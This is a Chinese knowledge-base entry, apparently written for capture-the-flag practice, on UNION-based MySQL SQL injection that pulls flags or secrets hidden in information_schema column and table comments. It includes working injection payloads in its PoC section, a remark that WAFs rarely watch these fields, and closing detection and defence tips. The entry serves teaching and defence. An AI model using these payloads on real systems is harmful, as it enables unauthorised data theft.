---
id: web-generic-sqli-information-schema-column-comment-hidden-data
title: 联合注入读 information_schema.columns.column_comment：提取藏在列注释中的隐藏数据
type: scenario
domain: web
path: web/generic/sqli
technique: information-schema-column-comment-extraction
tags:
- sqli
- mysql
- union
- information-schema
- metadata
- data-exposure
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1138
  verified_at: '2026-12-13T08:53:23+08:00'
  notes: 已对照原文与图片04核对union闭合与column_comment偏移读取一致
url: /docs/web/generic/sqli/web-generic-sqli-information-schema-column-comment-hidden-data/
draft: false
kb_aliases:
- column_comment 取数
- 列注释藏 flag
- schema 注释反查
- table_comment 读取
- information_schema 注释
---

## 一句话结论

MySQL 的列注释与表注释存放在 `information_schema.columns.column_comment` 和 `information_schema.tables.table_comment` 中；当业务把敏感数据（如 flag、密钥）写进注释而不是表数据时，常规 dump 表值拿不到，需在联合注入里查询这两个元数据字段，按 `limit` 偏移逐行取出。

## 原理

- information_schema 是 MySQL 的元数据库：`COLUMN_COMMENT` 保存建表时 `COMMENT '...'` 定义的列注释，`TABLE_COMMENT` 保存表注释；它们对具备该对象权限的用户可见，与表内数据独立存放。
- 应用若把提示、密钥或 flag 写在 `COMMENT` 子句里，SELECT 业务字段永远取不到；必须显式查询 information_schema 的注释列。
- 联合注入时把子查询放进回显位即可；目标表多个列都带注释时，用 `limit offset,1` 逐条按偏移取。
- 注释属于 DDL 元数据，很多 WAF 的 SQLi 规则关注数据表名与危险函数，对 `column_comment` 这类元数据字段覆盖较少，通过率更高。

## 触发条件

- 存在联合注入（示例为字符串+括号闭合 `")`，回显位数与查询列数一致）。
- 当前数据库用户对目标表有可见权限（information_schema 只显示有权限的对象）。
- 敏感数据确实位于列/表注释（题目提示“重要东西写在注释里”，或枚举 schema 时发现）。
- 注释字段未被业务查询引用，直接 dump 表值会漏掉。

## 利用步骤

1. 确认注入与闭合：在数字后加 `")` 等闭合字符串与括号，用 `order by` / `union select` 确认回显位数。
2. 常规枚举库名、表名、列名（`information_schema.tables` / `columns`），定位 `flag` 表与可疑列。
3. 若 dump 表值为空或提示去别处找，转查注释：
   - 列注释：`select column_comment from information_schema.columns where table_name='flag' and table_schema=database() limit 1,1`
   - 表注释：`select table_comment from information_schema.tables where table_name='flag' and table_schema=database()`
4. 按 `limit` 偏移遍历所有列，拼出完整注释内容。

## PoC

```text
# 闭合字符串与括号，确认回显位数（示例两列）
1") union select 1,2-- -

# 逐行偏移读取 flag 表各列的注释
1") union select 1,(select column_comment from information_schema.columns where table_name='flag' and table_schema=database() limit 0,1)
1") union select 1,(select column_comment from information_schema.columns where table_name='flag' and table_schema=database() limit 1,1)

# 表注释
1") union select 1,(select table_comment from information_schema.tables where table_name='flag' and table_schema=database())
```

回显位出现形如 `flag{...}` 的注释内容即取到隐藏数据。

## 变体与关联

- 注释位置：`column_comment`、`table_comment`；PostgreSQL 对应 `pg_description`、Oracle 对应 `all_col_comments`，需换系统表。
- 元数据取数延伸：表名/列名本身也可承载信息（把数据编码进对象名）；`information_schema.processlist` 可观察其他会话 SQL。
- 关联：[[web-generic-sqli-mssql-top-not-in-information-schema-enumeration]]（同类元数据枚举思路）、[[web-generic-sqli-schema-auto-increment-columns-information-bypass]]（information_schema 字段访问绕过）。
- 边界：注释随建表语句产生，改建表方式或迁移数据库可能丢失；用户无对象权限时注释不可见。

## 检测与防御

- 防御：不要把密钥、flag 或业务敏感信息写入表/列注释；代码评审检查 `COMMENT` 子句与建表脚本。
- 检测：SQL 中出现 `information_schema.columns` / `column_comment` / `table_comment` 访问；异常 union 查询与 limit 偏移遍历特征。
- 加固：最小权限数据库账号；WAF 补充元数据字段规则；敏感数据放受控的密钥管理系统。
